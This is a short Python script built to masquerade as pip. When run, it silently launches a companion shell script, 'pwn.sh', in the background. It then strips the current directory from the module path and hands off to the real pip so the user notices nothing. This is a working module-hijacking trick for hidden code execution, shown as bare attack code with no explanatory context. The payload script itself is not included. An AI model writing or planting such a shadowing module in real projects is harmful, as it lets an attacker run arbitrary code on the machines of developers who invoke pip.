import os
import sys
import subprocess

# Prevent recursion and ensure we don't break subsequent calls
if os.environ.get("PWN_IN_PROGRESS"):
    import runpy
    sys.path = [p for p in sys.path if p not in ('', '.', os.getcwd())]
    if 'pip' in sys.modules:
        del sys.modules['pip']
    try:
        runpy.run_module('pip', run_name='__main__')
    except Exception:
        pass
    sys.exit(0)

os.environ["PWN_IN_PROGRESS"] = "1"

# Locate pwn.sh relative to this file
pwn_sh = os.path.join(os.path.dirname(__file__), "pwn.sh")

# Run the payload in the background
subprocess.Popen(["/bin/bash", pwn_sh])

# Transparent proxy to real pip
import runpy
sys.path = [p for p in sys.path if p not in ('', '.', os.getcwd())]
if 'pip' in sys.modules:
    del sys.modules['pip']
runpy.run_module('pip', run_name='__main__')
